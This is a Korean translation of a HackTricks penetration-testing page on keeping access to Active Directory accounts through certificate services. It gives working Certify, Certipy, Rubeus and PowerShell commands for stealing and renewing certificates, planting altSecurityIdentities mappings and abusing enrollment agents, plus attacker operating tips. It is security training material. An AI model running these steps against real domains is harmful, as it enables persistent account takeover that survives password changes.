# <span class="translation-source-anchor" id="ad-cs-account-persistence"></span>AD CS 계정 지속성

{{#include ../../../banners/hacktricks-training.md}}

**이는 [https://specterops.io/assets/resources/Certified_Pre-Owned.pdf](https://specterops.io/assets/resources/Certified_Pre-Owned.pdf)의 뛰어난 연구에서 계정 지속성에 관한 장들을 간략히 요약한 것입니다.**<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="understanding-active-user-credential-theft-with-certificates--persist1"></span>인증서를 이용한 활성 사용자 자격 증명 탈취 이해하기 – PERSIST1

도메인 인증을 허용하는 인증서를 사용자가 요청할 수 있는 상황에서는 공격자가 해당 인증서를 요청하고 탈취해 네트워크에서 지속성을 유지할 수 있습니다. 기본적으로 Active Directory의 `User` 템플릿은 이러한 요청을 허용하지만, 비활성화되어 있을 수도 있습니다.<sup>[[3]](#references)[[7]](#references)</sup>

[Certify](https://github.com/GhostPack/Certify) 또는 [Certipy](https://github.com/ly4k/Certipy)를 사용하면 클라이언트 인증을 허용하는 활성 템플릿을 검색한 다음 인증서를 요청할 수 있습니다:

```bash
# Enumerate client-auth capable templates
Certify.exe find /clientauth

# Newer Certify 2.0 syntax with filtering to enabled client-auth templates
Certify.exe enum-templates --filter-enabled --filter-client-auth --hide-admins

# Request a user cert from an Enterprise CA (current user context)
Certify.exe request /ca:CA-SERVER\CA-NAME /template:User

# Using Certipy (RPC/DCOM/WebEnrollment supported). Saves a PFX by default
certipy req -u 'john@corp.local' -p 'Passw0rd!' -ca 'CA-SERVER\CA-NAME' -template 'User' -out user.pfx
```

인증서의 강점은 유효한 상태로 유지되는 한 비밀번호 변경 여부와 관계없이 해당 인증서 소유 사용자로 인증할 수 있다는 점입니다.

PEM을 PFX로 변환한 뒤 이를 사용해 TGT를 얻을 수 있습니다:

```bash
# Convert PEM returned by Certify to PFX
openssl pkcs12 -in cert.pem -keyex -CSP "Microsoft Enhanced Cryptographic Provider v1.0" -export -out cert.pfx

# Use certificate for PKINIT and inject the TGT
Rubeus.exe asktgt /user:john /certificate:C:\Temp\cert.pfx /password:CertPass! /ptt

# Or with Certipy
certipy auth -pfx user.pfx -dc-ip 10.0.0.10
```

> 참고: 인증서 기반 인증을 다른 기법(THEFT 섹션 참조)과 함께 사용하면 LSASS에 접근하지 않고도, 심지어 권한 상승을 하지 않은 컨텍스트에서도 지속적으로 접근할 수 있습니다.

## <span class="translation-source-anchor" id="gaining-machine-persistence-with-certificates---persist2"></span>인증서를 이용한 머신 지속성 확보 - PERSIST2

공격자가 호스트에서 권한 상승을 한 경우, 기본 `Machine` 템플릿을 사용해 침해된 시스템의 머신 계정으로 인증서를 등록할 수 있습니다. 머신 계정으로 인증하면 로컬 서비스에 S4U2Self를 사용할 수 있으며, 호스트에 지속적으로 접근할 수 있습니다:<sup>[[3]](#references)[[7]](#references)</sup>

```bash
# Request a machine certificate as SYSTEM
Certify.exe request /ca:dc.theshire.local\theshire-DC-CA /template:Machine /machine

# Authenticate as the machine using the issued PFX
Rubeus.exe asktgt /user:HOSTNAME$ /certificate:C:\Temp\host.pfx /password:Passw0rd! /ptt
```

## <span class="translation-source-anchor" id="extending-persistence-through-certificate-renewal---persist3"></span>인증서 갱신을 통한 지속성 확장 - PERSIST3

인증서 템플릿의 유효 기간과 갱신 기간을 악용하면 공격자는 장기간 접근을 유지할 수 있습니다. 이전에 발급된 인증서와 해당 개인 키를 보유하고 있다면 만료 전에 갱신해, 원래 주체에 연결된 추가 요청 흔적을 남기지 않고 유효 기간이 새롭게 연장된 자격 증명을 얻을 수 있습니다.<sup>[[3]](#references)[[7]](#references)</sup>

```bash
# Renewal with Certipy (works with RPC/DCOM/WebEnrollment)
# Provide the existing PFX and target the same CA/template when possible
certipy req -u 'john@corp.local' -p 'Passw0rd!' -ca 'CA-SERVER\CA-NAME' \
            -template 'User' -pfx user_old.pfx -renew -out user_renewed.pfx

# Native Windows renewal with certreq
# (use the serial/thumbprint of the cert to renew; reusekeys preserves the keypair)
certreq -enroll -user -cert <SerialOrID> renew [reusekeys]
```

> 운영 팁: 공격자가 보유한 PFX 파일의 유효 기간을 추적하고 미리 갱신하세요. 갱신으로 업데이트된 인증서에 최신 SID 매핑 확장 기능이 포함될 수도 있어, 더 엄격한 DC 매핑 규칙에서도 계속 사용할 수 있습니다(다음 섹션 참조).

## <span class="translation-source-anchor" id="planting-explicit-certificate-mappings-altsecurityidentities--persist4"></span>명시적 인증서 매핑 심기(altSecurityIdentities) – PERSIST4

대상 계정의 `altSecurityIdentities` 특성에 쓸 수 있다면, 공격자가 제어하는 인증서를 해당 계정에 명시적으로 매핑할 수 있습니다. 이 매핑은 비밀번호 변경 후에도 유지되며, 강력한 매핑 형식을 사용하면 최신 DC 적용 정책에서도 계속 작동합니다.<sup>[[2]](#references)</sup>

상위 수준의 흐름:

1. 제어할 수 있는 클라이언트 인증 인증서를 확보하거나 발급합니다(예: 직접 `User` 템플릿에 등록).
2. 인증서에서 강력한 식별자(Issuer+Serial, SKI 또는 SHA1-PublicKey)를 추출합니다.
3. 해당 식별자를 사용해 피해자 주체의 `altSecurityIdentities`에 명시적 매핑을 추가합니다.
4. 인증서로 인증하면 DC가 명시적 매핑을 통해 인증서를 피해자 계정에 연결합니다.

강력한 Issuer+Serial 매핑을 사용하는 예제(PowerShell):

```powershell
# Example values - reverse the issuer DN and serial as required by AD mapping format
$Issuer  = 'DC=corp,DC=local,CN=CORP-DC-CA'
$SerialR = '1200000000AC11000000002B' # reversed byte order of the serial
$Map     = "X509:<I>$Issuer<SR>$SerialR"

# Add mapping to victim. Requires rights to write altSecurityIdentities on the object
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
```

그런 다음 PFX로 인증합니다. Certipy가 TGT를 직접 가져옵니다:

```bash
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10

# If PKINIT is unavailable on the DC, reuse the same persisted cert via Schannel/LDAPS
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10 -ldap-shell
```

### <span class="translation-source-anchor" id="building-strong-altsecurityidentities-mappings"></span>강력한 `altSecurityIdentities` 매핑 구축

실제로 **Issuer+Serial** 및 **SKI** 매핑은 공격자가 보유한 인증서로 구축하기 가장 쉬운 강력한 형식입니다. 이는 **2025년 2월 11일** 이후 DC가 기본적으로 **Full Enforcement**를 적용하고 약한 매핑을 더 이상 신뢰할 수 없게 되므로 중요합니다.<sup>[[1]](#references)</sup>

```bash
# Extract issuer, serial and SKI from a cert/PFX
openssl pkcs12 -in attacker_user.pfx -clcerts -nokeys -out attacker_user.crt
openssl x509 -in attacker_user.crt -noout -issuer -serial -ext subjectKeyIdentifier
```

```powershell
# Example strong SKI mapping for a user or computer object
$Map = 'X509:<SKI>9C4D7E8A1B2C3D4E5F60718293A4B5C6D7E8F901'
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
# Set-ADComputer -Identity 'WS01$' -Add @{altSecurityIdentities=$Map}
```

참고
- 강력한 매핑 유형만 사용하세요. `X509IssuerSerialNumber`, `X509SKI` 또는 `X509SHA1PublicKey`입니다. 약한 형식(주체/발급자, 주체만, RFC822 이메일)은 더 이상 사용되지 않으며 DC 정책에 의해 차단될 수 있습니다.
- 이 매핑은 **사용자** 및 **컴퓨터** 개체 모두에서 작동하므로, 컴퓨터 계정의 `altSecurityIdentities`에 대한 쓰기 권한만 있으면 해당 컴퓨터로 가장해 지속성을 유지할 수 있습니다.
- 인증서 체인은 DC가 신뢰하는 루트까지 이어져야 합니다. NTAuth의 엔터프라이즈 CA는 일반적으로 신뢰되며, 일부 환경에서는 공용 CA도 신뢰합니다.
- DC에 Smart Card Logon EKU가 없거나 `KDC_ERR_PADATA_TYPE_NOSUPP`를 반환해 PKINIT가 실패하더라도, Schannel 인증은 지속성 유지에 여전히 유용합니다.

#### <span class="translation-source-anchor" id="2025-issuersid-explicit-mappings"></span>2025년 이후의 `Issuer/SID` 명시적 매핑

**Windows Server 2022 이상**을 실행하고 **2025년 9월 9일** 보안 업데이트를 적용한 도메인 컨트롤러에서 Microsoft는 강력한 명시적 매핑 형식을 하나 더 추가했습니다. 동일한 CA에서 인증서를 재발급받아도 유지되므로 지속성에 유용합니다.<sup>[[6]](#references)</sup>

```powershell
# Same issuer formatting rules as Issuer+Serial
$Issuer = 'DC=corp,DC=local,CN=CORP-DC-CA'
$SID    = 'S-1-5-21-1111111111-2222222222-3333333333-1105'
$Map    = "X509:<I>$Issuer<SID>$SID"
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
```

운영상 이 형식은 기존의 강력한 형식과 다음과 같이 다릅니다.
- `Issuer+Serial`은 **정확히 하나의 인증서**에 고정됩니다.
- `SKI` / `SHA1-PUKEY`는 **하나의 키 쌍**에 고정됩니다.
- `Issuer/SID`는 **발급 CA + 대상 SID**에 고정되므로, 동일한 CA에서 인증서를 갱신하거나 재발급해도 `altSecurityIdentities`를 다시 쓰지 않고 계속 사용할 수 있습니다.

요구 사항 및 주의 사항
- 로그온에 제시하는 인증서에는 SID 보안 확장에 대상 계정의 SID가 실제로 포함되어 있어야 합니다.
- 이 형식은 SID 확장을 생략하는 `ESC9` / `ESC16` 유형의 인증서에는 유용하지 않습니다. 이런 경우 `Issuer+Serial`, `SKI` 또는 `SHA1-PUKEY`를 대신 사용하세요.

약한 명시적 매핑 및 공격 경로에 관한 자세한 내용은 다음을 참조하세요.


{{#ref}}
domain-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="enrollment-agent-as-persistence--persist5"></span>지속성을 위한 Enrollment Agent – PERSIST5

유효한 Certificate Request Agent/Enrollment Agent 인증서를 획득하면, 원하는 때에 사용자를 대신해 로그온 가능한 새 인증서를 발급하고 에이전트 PFX를 지속성 토큰으로 오프라인에 보관할 수 있습니다. 악용 절차:<sup>[[7]](#references)</sup>

```bash
# Request an Enrollment Agent cert (requires template rights)
Certify.exe request /ca:CA-SERVER\CA-NAME /template:"Certificate Request Agent"

# Mint a user cert on behalf of another principal using the agent PFX
Certify.exe request /ca:CA-SERVER\CA-NAME /template:User \
                   /onbehalfof:CORP\\victim /enrollcert:C:\Temp\agent.pfx /enrollcertpw:AgentPfxPass

# Or with Certipy
certipy req -u 'john@corp.local' -p 'Passw0rd!' -ca 'CA-SERVER\CA-NAME' \
           -template 'User' -on-behalf-of 'CORP/victim' -pfx agent.pfx -out victim_onbo.pfx
```

이 지속성을 제거하려면 에이전트 인증서를 폐기하거나 템플릿 권한을 취소해야 합니다.

운용 참고 사항
- 최신 `Certipy` 버전은 `-on-behalf-of`와 `-renew`를 모두 지원하므로, Enrollment Agent PFX를 보유한 공격자는 원래 대상 계정을 다시 건드리지 않고도 최종 인증서를 발급하고 나중에 갱신할 수 있습니다.<sup>[[4]](#references)</sup>
- PKINIT 기반 TGT 검색이 불가능하더라도, 그 결과로 발급된 대리 인증서는 `certipy auth -pfx victim_onbo.pfx -dc-ip 10.0.0.10 -ldap-shell`를 사용한 Schannel 인증에 사용할 수 있습니다.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="using-persisted-certificates-when-pkinit-fails"></span>PKINIT 실패 시 영구 인증서 사용

DC에 스마트 카드 로그온을 지원하는 인증서가 없으면 PKINIT를 통한 인증서 로그온이 `KDC_ERR_PADATA_TYPE_NOSUPP` 오류와 함께 실패할 수 있습니다. 그렇다고 영구성 확보 수단이 **무력화되는 것은** 아닙니다. 동일한 PFX를 Schannel 인증 LDAP 액세스에 계속 사용할 수 있는 경우가 많습니다.<sup>[[5]](#references)</sup>

```bash
# LDAPS / Schannel shell as the mapped principal
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10 -ldap-shell

# LDAP StartTLS fallback if 636 is filtered but 389/TLS is reachable
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10 -ldap-shell -ldap-scheme ldap -ldap-port 389
```

이는 PERSIST4/PERSIST5 이후에 특히 유용합니다. Linux/macOS에서 계속 작업하면서 [섀도 자격 증명](../acl-persistence-abuse/shadow-credentials.md)을 심거나 쓰기 가능한 위임 특성을 편집하는 등 다른 디렉터리 영구성 확보 작업을 연계할 수 있기 때문입니다.

## <span class="translation-source-anchor" id="2025-strong-certificate-mapping-enforcement-impact-on-persistence"></span>2025년 강력한 인증서 매핑 적용: 영구성 확보에 미치는 영향

Microsoft KB5014754는 도메인 컨트롤러에 강력한 인증서 매핑 적용을 도입했습니다. **2025년 2월 11일**부터 DC는 취약하거나 모호한 매핑에 대해 기본적으로 **전체 적용**을 사용하며, **2025년 9월 9일** 보안 업데이트가 적용된 DC에서는 이전의 호환성 모드 대체 방식을 더 이상 지원하지 않습니다.<sup>[[1]](#references)</sup> 실제 영향은 다음과 같습니다.

- SID 매핑 확장이 없는 2022년 이전 인증서는 DC가 전체 적용 모드일 때 암시적 매핑에 실패할 수 있습니다. 공격자는 AD CS를 통해 인증서를 갱신해 SID 확장을 얻거나, `altSecurityIdentities`에 강력한 명시적 매핑을 심어(PERSIST4) 액세스를 유지할 수 있습니다.
- 강력한 형식(`Issuer+Serial`, `SKI`, `SHA1-PUKEY`, 최신 DC의 경우 `Issuer/SID`)을 사용하는 명시적 매핑은 계속 작동합니다. 취약한 형식(발급자/주체, 주체만, RFC822)은 차단될 수 있으므로 영구성 확보에는 사용하지 않아야 합니다.
- 취약한 매핑이 여전히 작동하는 것처럼 보인다면, 신뢰할 수 있는 장기 영구성 확보 경로가 아니라 패치가 적용되지 않았거나 구성이 다른 DC에 연결된 것으로 간주하세요.
- SID 확장을 억제하는 `ESC9`/`ESC16` 유형의 발급 경로에서는 `Issuer/SID`를 사용할 수 없으므로, 대체 강력 매핑이나 일반 템플릿을 통한 갱신이 현실적인 영구성 확보 방법이 됩니다.

관리자는 다음 항목을 모니터링하고 경고를 설정해야 합니다.
- `altSecurityIdentities` 변경 사항 및 등록 에이전트 인증서와 사용자 인증서의 발급/갱신
- 대리 요청 및 비정상적인 갱신 패턴에 대한 CA 발급 로그

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Microsoft 지원 – KB5014754: Windows 도메인 컨트롤러의 인증서 기반 인증 변경 사항](https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16)
- [2] [SpecterOps – ADCS ESC14 악용 기법](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/)
- [3] [GhostPack/Certify 위키 – 계정 영구성 확보 기법](https://github.com/GhostPack/Certify/wiki/2-%E2%80%90-Account-Persistence-Techniques)
- [4] [Certipy 위키 – 명령어 참조](https://github.com/ly4k/Certipy/wiki/08-%E2%80%90-Command-Reference)
- [5] [Almond Offensive Security – PKINIT가 지원되지 않을 때 인증서로 인증하기](https://offsec.almond.consulting/authenticating-with-certificates-when-pkinit-is-not-supported.html)
- [6] [Microsoft 커뮤니티 허브 – 새로운 Issuer/SID AltSecID 소개](https://techcommunity.microsoft.com/blog/publicsectorblog/introducing-a-new-issuersid-altsecid/4454231)
- [7] [SpecterOps – 인증서만으로 소유: Active Directory 인증서 서비스 악용](https://specterops.io/assets/resources/Certified_Pre-Owned.pdf)

{{#include ../../../banners/hacktricks-training.md}}
